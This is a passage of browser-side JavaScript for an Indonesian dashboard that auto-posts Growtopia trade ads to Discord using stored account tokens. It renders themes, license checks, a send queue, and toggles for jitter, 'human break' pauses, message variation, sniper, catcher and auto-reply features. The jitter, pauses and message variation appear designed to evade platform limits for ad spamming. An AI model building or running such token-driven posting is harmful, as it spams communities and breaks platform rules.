    if(yt){
      inner.innerHTML=`<iframe src="https://www.youtube-nocookie.com/embed/${yt[1]}?rel=0" style="width:100%;height:205px;border:none;border-radius:11px;display:block" allow="autoplay;encrypted-media" allowfullscreen></iframe>`;
    }else if(/\.(jpg|jpeg|png|webp|gif)(\?|$)/i.test(v)){
      inner.innerHTML=`<img src="/api/tema_video?v=${encodeURIComponent(v)}" style="width:100%;height:205px;aspect-ratio:16/9;object-fit:cover;border-radius:11px;display:block;background:#000">`;
    }else{
      inner.innerHTML=`<video id="vidTema" controls autoplay loop muted playsinline preload="auto" onseeking="if(this.currentTime>0.5)this.dataset.targetSeek=this.currentTime;" onplay="if(this.dataset.targetSeek){let t=parseFloat(this.dataset.targetSeek);this.dataset.targetSeek=\"\";if(Math.abs(this.currentTime-t)>1.5)this.currentTime=t;}if(!this.muted&&this.volume>0&&window._pauseBgmForVid)window._pauseBgmForVid();" onvolumechange="if(!this.muted&&this.volume>0){if(window._pauseBgmForVid)window._pauseBgmForVid();}else{if(window._resumeBgmFromVid)window._resumeBgmFromVid();}" onclick="if(this.muted){this.muted=false;this.volume=1;}" style="width:100%;height:205px;aspect-ratio:16/9;object-fit:cover;border-radius:11px;display:block;background:#000"></video>`;let _vEl=document.getElementById("vidTema");if(_vEl){fetch("/api/tema_video?v="+encodeURIComponent(v)).then(r=>r.ok?r.blob():null).then(b=>{if(b&&_vEl){if(_vEl.dataset.blobUrl)try{URL.revokeObjectURL(_vEl.dataset.blobUrl)}catch(e){}let u=URL.createObjectURL(b);_vEl.dataset.blobUrl=u;_vEl.src=u;_vEl.play().catch(()=>{});}}).catch(()=>{if(_vEl)_vEl.src="/api/tema_video?v="+encodeURIComponent(v);});}
    }
  }
  let _showV=(!window._activeTab||window._activeTab==='post');
  wrap.style.display=_showV?'block':'none';
  let _vEl=document.getElementById('vidTema');
  if(_vEl){
    if(_showV){
      if(_vEl.paused)_vEl.play().catch(()=>{});
      if(!_vEl.muted&&_vEl.volume>0&&window._pauseBgmForVid)window._pauseBgmForVid();
    }else{
      if(!_vEl.paused)_vEl.pause();
      if(window._resumeBgmFromVid)window._resumeBgmFromVid();
    }
  }
}
const _PTG_TEMAS={
  natal:{bg:'#12080c',hdr:'linear-gradient(135deg,#991b1b,#15803d)',card:'rgba(36,14,20,.88)',bdr:'rgba(251,191,36,.32)',ico:['❄','🎄','✨'],tt:'🎄 WINTERFEST × GROWTOPIA EDITION 🎁',sub:'Selamat Natal & Tahun Baru! Semoga profit WL/DL melimpah ❄️',ch:'🎅'},
  lebaran:{bg:'#071c15',hdr:'linear-gradient(135deg,#065f46,#b45309)',card:'rgba(12,38,30,.9)',bdr:'rgba(251,191,36,.3)',ico:['🌙','✨','⭐'],tt:'🌙 RAMADAN & IDUL FITRI EDITION 🕌',sub:'Selamat menunaikan ibadah puasa & Lebaran! Berkah & profit WL/DL ✨',ch:'🕌'},
  tahun_baru:{bg:'#090d1f',hdr:'linear-gradient(135deg,#1d4ed8,#7e22ce)',card:'rgba(18,24,52,.9)',bdr:'rgba(96,165,250,.35)',ico:['🎆','✨','🎊'],tt:'🎆 HAPPY NEW YEAR EDITION 🎊',sub:'Tahun baru, semangat baru! Gas terus auto-post & borong BGL 🚀',ch:'🥂'},
  imlek:{bg:'#1c0608',hdr:'linear-gradient(135deg,#b91c1c,#d97706)',card:'rgba(45,10,14,.9)',bdr:'rgba(251,191,36,.4)',ico:['🧧','🏮','✨'],tt:'🧧 LUNAR NEW YEAR × GROWTOPIA 🏮',sub:'Gong Xi Fa Cai! Semoga hoki angpao & profit BGL mengalir deras 💰',ch:'🐉'},
  valentine:{bg:'#1d0814',hdr:'linear-gradient(135deg,#be185d,#e11d48)',card:'rgba(46,14,32,.9)',bdr:'rgba(244,114,182,.35)',ico:['💖','🌸','💕'],tt:'💖 VALENTINE WEEK × GROWTOPIA 🌹',sub:'Sebarkan cinta & promo terbaikmu! Semoga dagangan laris manis 💕',ch:'💘'},
  st_patrick:{bg:'#051b11',hdr:'linear-gradient(135deg,#047857,#65a30d)',card:'rgba(10,40,26,.9)',bdr:'rgba(52,211,153,.35)',ico:['🍀','🪙','✨'],tt:'🍀 ST. PATRICK WEEK × GROWTOPIA 🌈',sub:'Semoga keberuntungan daun semanggi & hujan WL menyertaimu! 🪙',ch:'🎩'},
  easter:{bg:'#160c28',hdr:'linear-gradient(135deg,#6d28d9,#0d9488)',card:'rgba(32,18,58,.9)',bdr:'rgba(167,139,250,.35)',ico:['🥚','🐰','🌷'],tt:'🥚 EASTER WEEK × GROWTOPIA 🐰',sub:'Selamat berburu telur kejutan & profit WL melimpah hari ini! 🌸',ch:'🐰'},
  summerfest:{bg:'#061a2b',hdr:'linear-gradient(135deg,#0284c7,#eab308)',card:'rgba(12,38,62,.9)',bdr:'rgba(56,189,248,.35)',ico:['☀️','🌊','🍍'],tt:'☀️ SUMMERFEST × GROWTOPIA EDITION 🏖️',sub:'Nikmati liburan musim panas sambil panen WL/DL otomatis! 🌊',ch:'🏄'},
  pineapple:{bg:'#1c1605',hdr:'linear-gradient(135deg,#ca8a04,#65a30d)',card:'rgba(44,35,10,.9)',bdr:'rgba(250,204,21,.4)',ico:['🍍','🕶️','🌴'],tt:'🍍 PINEAPPLE PARTY × GROWTOPIA 🌴',sub:'Waktunya pesta nanas! Semoga lapak vend & iklanmu ramai terus 🕶️',ch:'🍍'},
  harvest:{bg:'#1c0e06',hdr:'linear-gradient(135deg,#c2410c,#a16207)',card:'rgba(45,22,10,.9)',bdr:'rgba(251,146,60,.35)',ico:['🌕','🍂','🥮'],tt:'🌕 HARVEST FESTIVAL × GROWTOPIA 🍂',sub:'Selamat merayakan musim panen! Semoga hasil trade melimpah ruah 🥮',ch:'🏮'},
  halloween:{bg:'#120924',hdr:'linear-gradient(135deg,#581c87,#ea580c)',card:'rgba(28,15,54,.9)',bdr:'rgba(249,115,22,.4)',ico:['🎃','🦇','👻'],tt:'🎃 HALLOWEEN × GROWTOPIA NIGHT 🦇',sub:'Trick or Treat! Waktunya berburu item langka & panen BGL 👻',ch:'🧙'},
  black_friday:{bg:'#070709',hdr:'linear-gradient(135deg,#18181b,#ca8a04)',card:'rgba(20,20,24,.94)',bdr:'rgba(234,179,8,.45)',ico:['💎','⚡','🏷️'],tt:'💎 BLACK FRIDAY × GROWTOPIA DEAL ⚡',sub:'Promo besar-besaran! Gaspol spam iklan & borong profit maksimal 🏷️',ch:'🤑'},
  cyberpunk:{bg:'#090b18',hdr:'linear-gradient(135deg,#0891b2,#c026d3)',card:'rgba(15,20,42,.92)',bdr:'rgba(34,211,238,.45)',ico:['⚡','💠','🤖'],tt:'⚡ CYBERPUNK EDGERUNNERS MODE 🤖',sub:'Sistem aktif di Night City! Auto-post kecepatan penuh tanpa batas 💠',ch:'🦾'},
  demon_slayer:{bg:'#1a0707',hdr:'linear-gradient(135deg,#991b1b,#ea580c)',card:'rgba(40,12,12,.92)',bdr:'rgba(248,113,113,.4)',ico:['🔥','🍁','⚔️'],tt:'🔥 DEMON SLAYER × HINOKAMI MODE ⚔️',sub:'Kobarkan semangat pernapasan api! Tebas target profit hari ini 🍁',ch:'👹'},
  solo_leveling:{bg:'#0c071c',hdr:'linear-gradient(135deg,#4c1d95,#7e22ce)',card:'rgba(22,14,48,.92)',bdr:'rgba(192,132,252,.45)',ico:['🔮','⚡','👑'],tt:'🔮 SOLO LEVELING × SHADOW MONARCH 👑',sub:'Arise! Pasukan bayangan siap menjalankan auto-post untukmu ⚡',ch:'🗡️'},
  sakura:{bg:'#180c18',hdr:'linear-gradient(135deg,#db2777,#7e22ce)',card:'rgba(38,18,38,.9)',bdr:'rgba(244,114,182,.38)',ico:['🌸','🍃','✨'],tt:'🌸 SAKURA NIGHT × ANIME EDITION 🍃',sub:'Suasana malam tenang di bawah kelopak sakura. Selamat beraktivitas ✨',ch:'🎎'}
};
function applyTema(t,bg){t=(t||'default').toLowerCase();if(_curTema!==t){_curTema=t;document.body.classList.remove('theme-natal','theme-lebaran','theme-custom-dyn');let cfg=_PTG_TEMAS[t];let sw=document.getElementById('snowWrap');if(cfg){if(t==='natal'||t==='lebaran'){document.body.classList.add('theme-'+t);}else{document.body.classList.add('theme-custom-dyn');document.body.style.setProperty('--bg',cfg.bg);document.body.style.setProperty('--hdr-grad',cfg.hdr);document.body.style.setProperty('--card',cfg.card);document.body.style.setProperty('--bdr',cfg.bdr);}if(sw){let h='';for(let i=0;i<18;i++){let l=Math.round(Math.random()*98),d=(5+Math.random()*6).toFixed(1),dl=(Math.random()*5).toFixed(1),sz=11+Math.round(Math.random()*7),em=cfg.ico[i%cfg.ico.length];h+=`<span class='snowflake' style='left:${l}%;animation-duration:${d}s;animation-delay:-${dl}s;font-size:${sz}px'>${em}</span>`;}sw.innerHTML=h;}}else{document.body.style.removeProperty('--bg');document.body.style.removeProperty('--hdr-grad');document.body.style.removeProperty('--card');document.body.style.removeProperty('--bdr');if(sw)sw.innerHTML='';}let tb=document.getElementById('temaBannerBox');let tc=document.getElementById('temaBannerCard');if(tb){if(cfg){tb.style.display='block';if(tc){tc.style.background=cfg.hdr;tc.innerHTML=`<div><div style="font-size:13px;font-weight:800;color:#fde047">${cfg.tt}</div><div style="font-size:11px;color:#f8fafc;margin-top:3px;opacity:.95">${cfg.sub}</div></div><div style="font-size:32px;margin-left:10px;filter:drop-shadow(0 2px 6px rgba(0,0,0,.4))">${cfg.ch}</div>`;}}else{tb.style.display='none';}}}if(bg&&bg.startsWith('http')&&window._curBgUrl!==bg){window._curBgUrl=bg;document.body.style.backgroundImage=`linear-gradient(rgba(10,14,24,.78),rgba(10,14,24,.88)),url('${bg}')`;document.body.style.backgroundSize='cover';document.body.style.backgroundAttachment='fixed';let bi=document.getElementById('temaBannerImg');if(bi){bi.src=bg;bi.style.display='block';}}}let gagalText="", firstLoad=true, _stP={}, _modeGagal=false;
async function api(p, d={}){let r=await fetch(p,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(d)}); return await r.json();}
function bukaSub(id){if(id==='m1' && window.muatChipTkAuto)muatChipTkAuto();document.querySelectorAll('.sub').forEach(s=>s.classList.remove('act'));document.getElementById(id).classList.add('act');let lock=(id==='m_preset');document.documentElement.style.overflow=lock?'hidden':'';document.body.style.overflow=lock?'hidden':'';document.body.style.touchAction=lock?'none':'';if(lock)window.scrollTo(0,0);if(id==='m1'){cekSaklarSrv();}if(id==='m2'){isiDropdownTokenAktif();muatStatusToken();muatPemetaan();if(!_allFiles.length)muatDaftarFile().then(isiKatMassal);else isiKatMassal();}if(id==='m3'){isiDropdownTokenAktif();segarkanPesan();setTimeout(segarkanPesan,300);}if(id==='m9'){muatRiwayatVF();}if(id==='m12'){isiDropdownTokenAktif();muatSniper();muatRadarLog();}}
function setBadge(id, on){let el=document.getElementById(id);if(!el)return;el.innerText=on?'ON':'OFF';el.className='m-st '+(on?'st-on':'st-off');}
window._ldProg = window._ldProg || 0;
window._ldTry = window._ldTry || 0;
function setLdUi(pct, step, hint, showBtn=false){
  let p = Math.min(100, Math.max(window._ldProg, pct));
  window._ldProg = p;
  let elP = document.getElementById('ldPct'), elB = document.getElementById('ldBar'), elS = document.getElementById('ldStep'), elH = document.getElementById('ldHint'), elBtn = document.getElementById('ldRetryBtn');
  if(elP) elP.innerText = p + '%';
  if(elB) elB.style.width = p + '%';
  if(elS && step) elS.innerText = step;
  if(elH && hint !== undefined) elH.innerText = hint;
  if(elBtn && showBtn) elBtn.style.display = 'inline-block';
}
async function refresh(){
  let ldScr = document.getElementById('layarLoading');
  let ldAktif = ldScr && ldScr.style.display !== 'none' && !window._ldForcePass;
  if(ldAktif){
    window._ldTry++;
    if(window._ldTry === 1) setLdUi(25, 'Menghubungkan ke server lokal...', 'Meminta data status & konfigurasi awal...');
    else if(window._ldTry <= 3) setLdUi(45, 'Memeriksa lisensi & server...', 'Sinkronisasi data promo / lisensi sedang berjalan...');
    else setLdUi(65, 'Menunggu respons server...', 'Koneksi agak lambat atau data belum siap. Anda bisa menunggu atau ketuk tombol di bawah.', true);
  }
  try{
    let s=await api('/api/status');
    if(!s || typeof s !== 'object'){
      if(ldAktif) setLdUi(50, 'Data status kosong', 'Server merespons tanpa data JSON. Mencoba ulang otomatis...', window._ldTry >= 3);
      setTimeout(refresh, 500);
      return;
    }
    if(!s.lis_status){
      if(ldAktif) setLdUi(70, 'Menunggu status lisensi...', 'Data lisensi belum terbaca (' + (s.msg || 'inisialisasi') + '). Mencoba ulang...', window._ldTry >= 3);
      setTimeout(refresh, 500);
      return;
    }
    if(ldAktif && !window._ldDone){window._ldDone=true;
      setLdUi(100, 'Selesai! Membuka aplikasi...', 'Semua data berhasil dimuat.');
      setTimeout(()=>{ if(ldScr) ldScr.style.display='none'; }, 550);
    }
    gagalText=s.gagal||"";
    window._IS_MAINT_MODE=(s.lis_status==="MAINT");if(s.maint_bgm||s.maint_bgm_url)window._MAINT_BGM_URL=(s.maint_bgm||s.maint_bgm_url);if(window._IS_MAINT_MODE&&window._triggerMaintBgm)window._triggerMaintBgm();if(s.lis_status!=="OK"){document.getElementById('layarLisensi').style.setProperty('display','block','important');document.getElementById('layarUtama').style.setProperty('display','none','important');document.querySelectorAll('.bnav,.bottom-nav,nav').forEach(el=>el.style.setProperty('display','none','important'));document.getElementById('sewaBadge').innerText=s.lis_status||'TERKUNCI';document.getElementById('lisInfo').innerText=s.lis_msg||'Silakan aktivasi lisensi terlebih dahulu.';document.getElementById('devIdBox').value=s.dev_id||'-';document.getElementById('adminInfo').innerText="Admin: "+(s.admin||'@petong');return;}
    document.getElementById('layarLisensi').style.setProperty('display','none','important');document.getElementById('layarUtama').style.removeProperty('display');document.getElementById('layarUtama').style.display='block';document.querySelectorAll('.bnav,.bottom-nav,nav').forEach(el=>el.style.removeProperty('display'));
    if(s.exp_ts && s.exp_ts>0){window._lisExpTs=Number(s.exp_ts);}else{window._lisExpTs=0;document.getElementById('sewaBadge').innerText=s.lis_msg||'Aktif';}
    if(window._lisExpTs>0){
      let _sisaL=Math.max(0,Math.floor(window._lisExpTs-(Date.now()/1000)));
      let _d=Math.floor(_sisaL/86400),_h=Math.floor((_sisaL%86400)/3600),_m=Math.floor((_sisaL%3600)/60),_sc=_sisaL%60;
      document.getElementById('sewaBadge').innerText=`${_d}H ${_h}J ${_m}M ${_sc}D`;
    }
    document.getElementById('statTk').innerText=s.jml_token;let _hjCnt=Object.values(_stP||{}).filter(x=>x&&x.status==='hijau').length;document.getElementById('statCh').innerText=_hjCnt>0?_hjCnt:s.jml_ch;
    document.getElementById('statRun').innerText=s.aktif?'ON':'OFF';document.getElementById('statRun').style.color=s.aktif?'#34d399':'#f87171';
    let bdr=document.getElementById("bdRun");if(bdr){bdr.innerText=s.aktif?"ON":"OFF";bdr.style.color=s.aktif?"#34d399":"#f87171";bdr.style.background=s.aktif?"rgba(16,185,129,.18)":"";bdr.style.borderColor=s.aktif?"rgba(52,211,153,.4)":"";}
    let br=document.getElementById('btnRun');
    if(br){br.className=s.aktif?'btn btn-stop':'btn btn-go';br.innerText=s.aktif?'⏹ HENTIKAN AUTO-POST':'▶ MULAI AUTO-POST';}
    let lb=document.getElementById('logBox');
    if(s.gagal)window._lastGagalTxt=s.gagal;if(lb && _modeGagal){let gb=document.getElementById('isiGagalBox');if(gb)gb.innerText=s.gagal||'Tidak ada catatan gagal saat ini.';}if(lb && !_modeGagal){
      if(s.log_data && s.log_data.items && s.log_data.items.length){
        let ld=s.log_data;
        let fmtT=(d)=>`<span class="cd-item" data-end="${Date.now()+d*1000}">${[Math.floor(d/3600),Math.floor((d%3600)/60),d%60].map(v=>String(v).padStart(2,'0')).join(':')}</span>`;
        let isSending=!!(ld.aktif_msg && ld.aktif_msg.includes('Sedang mengirim'));
        let rows=ld.items.map(it=>{
          let nm=(it.nama||'').slice(0,17).padEnd(17,' ');
          let isP=it.st==='proses';
          let stHtml='';
          if(it.st==='mati'){stHtml=`<span style="color:#ef4444;font-weight:bold">✖ ${escH(it.err||'Token Mati')}</span>`;}
          else if(isP){stHtml='<span style="color:#fbbf24;font-weight:bold">🚀 Mengirim...</span>';}
          else if((it.st==='gagal'||it.last_st==='gagal') && it.sisa>0){stHtml=`<span style="color:#f87171">✖ Gagal</span> <span style="color:#fbbf24">• ⏳ ${fmtT(it.sisa)}</span>`;}else if(it.st==='gagal'){stHtml=`<span style="color:#f87171">✖ Gagal${it.sisa>0?' • ⏳ '+fmtT(it.sisa):''}</span>`;}
          else if(it.st==='limit'||(it.last_st==='limit' && it.sisa>0)){stHtml=`<span style="color:#fb923c">⚠️ Limit${it.sisa>0?' • ⏳ '+fmtT(it.sisa):''}</span>`;}
          else if((it.st==='sukses'||it.last_st==='sukses') && it.sisa>0){stHtml=`<span style="color:#34d399">✔ Sukses</span> <span style="color:#fbbf24">• ⏳ ${fmtT(it.sisa)}</span>`;}
          else if(it.sisa>0){stHtml=`<span style="color:#fbbf24">⏳ Jeda ${fmtT(it.sisa)}</span>`;}
          else{stHtml='<span style="color:#38bdf8">✔ Siap</span>';}
          return `<div class="${isP?'row-sending':''}" style="display:flex;align-items:center;justify-content:space-between;gap:6px;font-family:monospace;font-size:11px;line-height:1.55;padding:1px 2px;${isP?'background:rgba(251,191,36,.12);border-radius:4px;':''}"><div style="min-width:0;flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap"><span style="color:#60a5fa">[${it.tk}]</span> <span style="color:${it.srv==='01_'?'#34d399':(it.srv==='02_'?'#c084fc':'#e2e8f0')}">${it.srv==='01_'?'🦖 ':(it.srv==='02_'?'🦉 ':'')}${escH((it.nama||'').trim())}</span></div><div style="flex-shrink:0;white-space:nowrap">${stHtml}</div></div>`;
        }).join('');
        window._jedaEndTs=ld.jeda_sisa>0?(Date.now()+(ld.jeda_sisa*1000)):0;
        window._jedaLbl=ld.jeda_label||'Menunggu jeda antar-channel';
        let sisaNow=window._jedaEndTs?Math.max(0,Math.ceil((window._jedaEndTs-Date.now())/1000)):0;
        let kp=Number(ld.kirim_prog||0);
        let kket=String(ld.kirim_ket||'');
        let kok=(ld.kirim_ok!==false);
        let isOkKet=/^sukses|berhasil|terkirim/i.test(kket.trim());let isErrKet=/gagal|terhapus|error|401|403|limit|slowmode|cooldown/i.test(kket);let barCol=isOkKet?"#10b981":(isErrKet?"#ef4444":(kp>=100?"#10b981":"#f59e0b"));
        if(isSending || (kp>0 && kp<100))window._hadSendProg=true;
        if(kp>=100 && window._hadSendProg && !window._done100Ts)window._done100Ts=Date.now();
        if(kp>0 && kp<100)window._done100Ts=0;
        let _show100=(kp>=100 && window._hadSendProg && window._done100Ts && (Date.now()-window._done100Ts)<2200);
        if(kp>=100 && !_show100)window._hadSendProg=false;
        let showBar=((isSending || (kp>0 && kp<100) || _show100) && (kp>0 || kket));
        if(kp>=100 && isOkKet)kket="Terkirim & Terverifikasi!";
        let gradBg=isOkKet?'linear-gradient(90deg,#059669,#34d399,#6ee7b7,#059669)':(isErrKet?'linear-gradient(90deg,#dc2626,#f87171,#fca5a5,#dc2626)':'linear-gradient(90deg,#0284c7,#38bdf8,#fbbf24,#38bdf8,#0284c7)');
        let progHtml=`<div style="min-height:40px;margin:6px 0;padding:6px 8px;background:rgba(15,23,42,.75);border:1px solid ${showBar?'rgba(56,189,248,.35)':'#1e293b'};border-radius:8px;display:flex;flex-direction:column;justify-content:center">${showBar?`<div style="display:flex;justify-content:space-between;align-items:center;font-size:10.5px;margin-bottom:5px"><span class="ptg-blink" style="color:${barCol};font-weight:bold;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;max-width:82%">⚡ ${escH(kket||'Mengirim pesan...')}</span><span style="color:#f8fafc;background:${barCol};padding:1px 6px;border-radius:99px;font-size:10px;font-weight:800">${kp}%</span></div><div style="width:100%;height:8px;background:#0f172a;border:1px solid #334155;border-radius:99px;overflow:hidden;box-shadow:inset 0 1px 3px rgba(0,0,0,.6)"><div class="ptg-prog-fill" style="width:${Math.min(100,Math.max(5,kp))}%;background-image:${gradBg};box-shadow:0 0 8px ${barCol}"></div></div>`:`<div style="display:flex;justify-content:space-between;align-items:center;font-size:10.5px;color:#64748b"><span>⏸️ Menunggu giliran kirim berikutnya...</span><span style="font-weight:bold">0%</span></div><div style="width:100%;height:5px;background:#0f172a;border-radius:99px;margin-top:4px;overflow:hidden"><div style="width:0%;height:100%"></div></div>`}</div>`;
        if(ld.last_info)window._lastInfoTxt=ld.last_info;
        let _liNow=ld.last_info||window._lastInfoTxt||'';
        let lastInfoHtml=_liNow?`<div id="logLastInfo" style="color:#34d399;margin:3px 0;word-break:break-word">${escH(_liNow)}</div>`:'';
        let subKet=(isSending?'🚀 Sedang memproses pengiriman...':(sisaNow>0?`⏳ ${escH(window._jedaLbl)} (${fmtT(sisaNow)})...`:`⏳ ${escH(window._jedaLbl||'Menunggu jeda antar-channel')}...`));
        let nTot=ld.items.filter(x=>x.srv==="01_").length,nSiap=ld.items.filter(x=>x.srv==="01_"&&x.sisa<=0&&x.st!=="mati").length,iTot=ld.items.filter(x=>x.srv==="02_").length,iSiap=ld.items.filter(x=>x.srv==="02_"&&x.sisa<=0&&x.st!=="mati").length;if(s.aktif&&nSiap===0&&iSiap===0&&!isSending)window._pernahJeda=true;window._jadwalSiapAlarm=!!(s.aktif&&window._pernahJeda&&(nSiap+iSiap>0||isSending));lb.innerHTML=`<div style="font-family:monospace;font-size:11px;font-weight:bold;color:#fbbf24;padding-bottom:4px;border-bottom:1px solid #334155">📋 ANTREAN JADWAL (TERDEKAT ➔ TERLAMA)</div><div style="display:flex;justify-content:space-between;align-items:center;font-size:10px;padding:4px 0;margin-bottom:4px;border-bottom:1px dashed #334155"><span><b style="color:#34d399">🦖 Nemo (${nSiap}/${nTot} Siap)</b> &nbsp; <b style="color:#c084fc">🦉 iHemo (${iSiap}/${iTot} Siap)</b></span><span style="color:#94a3b8">${ld.done||0}/${ld.total||0} Jeda</span></div><div id="logScrollArea" style="max-height:230px;overflow-y:auto;padding-bottom:6px;border-bottom:1px dashed #334155">${rows}</div><div style="font-family:monospace;font-size:10.5px;padding:5px 0;margin-bottom:6px;border-bottom:1px solid #1e293b"><span style="color:#f87171;font-weight:bold">Merah=Jeda DC</span> &nbsp; <span style="color:#34d399;font-weight:bold">Hijau=Jeda File</span> &nbsp; <span style="color:#e2e8f0;font-weight:bold"></span></div><div style="font-family:monospace;font-size:11px;line-height:1.5;color:#cbd5e1"><div style='white-space:nowrap;overflow:hidden;text-overflow:ellipsis'>${escH(ld.aktif_msg||'')}</div>${progHtml}${lastInfoHtml}<div id="logJedaStatus" style="color:#fbbf24">${subKet}</div></div>`;
        let sc=document.getElementById('logScrollArea');
        if(sc){
          if(isSending){
            let actRow=sc.querySelector('.row-sending');
            sc.scrollTop=actRow?Math.max(0,actRow.offsetTop-sc.offsetTop-24):0;
          }else{
            sc.scrollTop=sc.scrollHeight;
          }
        }
      }else{
        lb.innerText=s.logs||"[READY] Sistem Petong DC siap digunakan.";
      }
    }
    if(window._cekTemaNow || _curTema!==(s.tema_app||'default') || _curVid!==(s.tema_video_url||'')){window._cekTemaNow=false;applyTema(s.tema_app,s.tema_bg_url);applyVideoTema(s.tema_video_url);if(window._syncBgmFromStatus)window._syncBgmFromStatus(s.tema_bgm_url);}if(typeof s.jeda_channel_global!=='undefined'){window._waktuJedaGlobal=s.jeda_channel_global;let ji0=document.getElementById('jedaInput');if(ji0 && (ji0.value==='' || ji0.value==='0') && document.activeElement!==ji0)ji0.value=s.jeda_channel_global;let bjg=document.getElementById('badgeJedaGlobal');if(bjg)bjg.innerText='Aktif: '+s.jeda_channel_global+'d';let ijg=document.getElementById('jedaGlobalInput');if(ijg && document.activeElement!==ijg)ijg.value=s.jeda_channel_global;}document.getElementById('devIdTab').value=s.dev_id;if(s.donasi_world){let dw=document.getElementById('donWorld');if(dw)dw.innerText=s.donasi_world;}if(s.donasi_ewallet){let de=document.getElementById('donWa');if(de)de.innerText=s.donasi_ewallet;}let qi=document.getElementById('donQrImg');if(qi){let targetQr=(s.donasi_qr_url&&s.donasi_qr_url.startsWith('http'))?('/api/donasi_qris?v='+encodeURIComponent(s.donasi_qr_url)):('https://api.qrserver.com/v1/create-qr-code/?size=200x200&data='+encodeURIComponent(s.donasi_ewallet||'081808442098'));if(qi.getAttribute('data-qr')!==targetQr){qi.setAttribute('data-qr',targetQr);qi.src=targetQr;}}
    let c=s.cfg||{};setBadge("bdJit",c.auto_jitter!==false);let vOn=c.auto_variasi_pesan!==false;setBadge("bdVar",vOn);let bv=document.getElementById("btnTogVar");if(bv){bv.innerText=(vOn?"🟢 Variasi Pesan: ON":"🔴 Variasi Pesan: OFF");bv.className="btn "+(vOn?"btn-go":"btn-stop");}setBadge("bdDel",!!c.hapus_pesan_lama);setBadge("bdSmart",c.smart_clean!==false);let hbOn=c.human_break_aktif!==false;setBadge("bdHB",hbOn);let bhb=document.getElementById("btnTogHB");if(bhb){bhb.innerText=(hbOn?"🟢 Human Break: ON":"🔴 Human Break: OFF");bhb.className="btn "+(hbOn?"btn-go":"btn-stop");}let fxOn=!!c.auto_fix_format;setBadge("bdFix",fxOn);let bfx=document.getElementById("btnTogFix");if(bfx){bfx.innerText=(fxOn?"🟢 Auto-Fix Format: ON":"🔴 Auto-Fix Format: OFF");bfx.className="btn "+(fxOn?"btn-go":"btn-stop");}setBadge("bdCatch",!!c.catcher_aktif);setBadge("bdSnip",!!c.sniper_aktif);setBadge("bdWake",c.auto_wake_bridge!==false);setBadge("bdAlSg",c.alarm_suara_getar!==false);document.getElementById("bdDelay").innerText=(c.waktu_jeda||30)+"d";if(firstLoad){firstLoad=false;document.getElementById('tokensArea').value=s.tokens_raw||"";document.getElementById('jedaGlobal').value=c.waktu_jeda||30;document.getElementById('chkCatcherOn').checked=!!c.catcher_aktif;document.getElementById('whCatcherUrl').value=c.catcher_webhook||"";document.getElementById('ivCatcher').value=c.catcher_interval||15;document.getElementById('tkCatcher').value=c.catcher_token_filter||"";document.getElementById('chkArOn').checked=!!c.auto_reply_aktif;document.getElementById('dmReplyTxt').value=c.auto_reply_dm||"";document.getElementById('arKeywords').value=c.auto_reply_keywords||"";document.getElementById('arCooldown').value=c.auto_reply_cooldown||5;document.getElementById('chkRcOn').checked=!!c.remote_dm_aktif;document.getElementById('rcOwnerId').value=c.remote_owner_id||"";document.getElementById('snToken').value=c.sniper_token||"0";document.getElementById('snInterval').value=c.sniper_interval||8;document.getElementById('snWebhook').value=c.sniper_webhook||"";document.getElementById('snAutoCopy').checked=c.sniper_autocopy!==false;segarkanPesan();}
  }catch(e){
    let ldScr2 = document.getElementById('layarLoading');
    if(ldScr2 && ldScr2.style.display !== 'none' && !window._ldForcePass){
      setLdUi(40, 'Koneksi terganggu, mencoba ulang...', 'Detail: ' + (e && e.message ? e.message : 'Gagal terhubung ke API lokal'), window._ldTry >= 3);
      setTimeout(refresh, 600);
    }
  }
}
async function togCepat(k){await api('/api/toggle_opsi',{key:k});refresh();}

async function konfirmSuaraGetar(){let isOn=document.getElementById('bdAlSg')?.innerText==='ON';let ok=await tanyaPopupModern('📳 Suara & Getar Alarm','Yakin ingin '+(isOn?'MEMATIKAN (Mode Senyap)':'MENGAKTIFKAN')+' Nada Suara & Getaran HP saat jadwal Auto-Post tiba?',isOn?'Ya, Senyapkan':'Ya, Aktifkan');if(ok)await togCepat('alarm_suara_getar');}
async function konfirmWakeBridge(){let isOn=document.getElementById('bdWake')?.innerText==='ON';let ok=await tanyaPopupModern('🔔 Alarm & Auto-Buka Layar','Yakin ingin '+(isOn?'MEMATIKAN':'MENGAKTIFKAN')+' Alarm & Auto-Buka Browser saat jadwal selesai?\n\n• Jalur Python murni sudah dikunci (100% wajib lewat Browser Bridge).\n• Aktifkan izin "Tampilkan di atas aplikasi lain" untuk Termux.',isOn?'Ya, Matikan':'Ya, Aktifkan');if(ok)await togCepat('auto_wake_bridge');}
document.addEventListener('visibilitychange',()=>{if(!document.hidden&&window._jadwalSiapAlarm===true&&document.getElementById('bdWake')?.innerText==='ON'&&document.getElementById('bdAlSg')?.innerText==='ON'){try{if(navigator.vibrate)navigator.vibrate([450,200,450,200,600]);let c=new(window.AudioContext||window.webkitAudioContext)();[880,1174].forEach((hz,ix)=>{let o=c.createOscillator(),g=c.createGain();o.frequency.value=hz;g.gain.setValueAtTime(0.18,c.currentTime+ix*0.28);g.gain.exponentialRampToValueAtTime(0.0001,c.currentTime+ix*0.28+0.35);o.connect(g);g.connect(c.destination);o.start(c.currentTime+ix*0.28);o.stop(c.currentTime+ix*0.28+0.36);});}catch(e){}}});
async function isiDropdownTokenAktif(){
  try{
    let r=await api('/api/info_tokens');
    let aktif=(r.items||[]).filter(x=>x.aktif);
    let bebasAuto=aktif.filter(x=>!x.dipakai_sniper);
    let optsAuto=bebasAuto.map(x=>`<option value="${parseInt(x.no,10)}">[#${x.no}] ${x.ket.replace('AKTIF ','')}</option>`).join('');
    if(!optsAuto) optsAuto='<option value="0">-- Semua Token Dipakai Sniper / Kosong --</option>';
    document.querySelectorAll('.sel-tk-aktif').forEach(el=>{let cur=el.value;el.innerHTML=optsAuto;if(cur && Array.from(el.options).some(o=>o.value===cur))el.value=cur;});window._itemsTkCache=r.items||[];if(window.renderChipTkAuto)renderChipTkAuto();
    let sn=document.getElementById('snToken');
    if(sn){
      let curSn=sn.value;
      let bebasSniper=aktif.filter(x=>!x.dipakai_autopost);
      if(bebasSniper.length===0){
        sn.innerHTML='<option value="-">[-] Lepas / Kosongkan Token (Semua token terpakai)</option>';
        sn.value='-';
      }else{
        let optsSn=bebasSniper.map(x=>`<option value="${parseInt(x.no,10)}">[#${x.no}] ${x.ket.replace('AKTIF ','')}</option>`).join('');
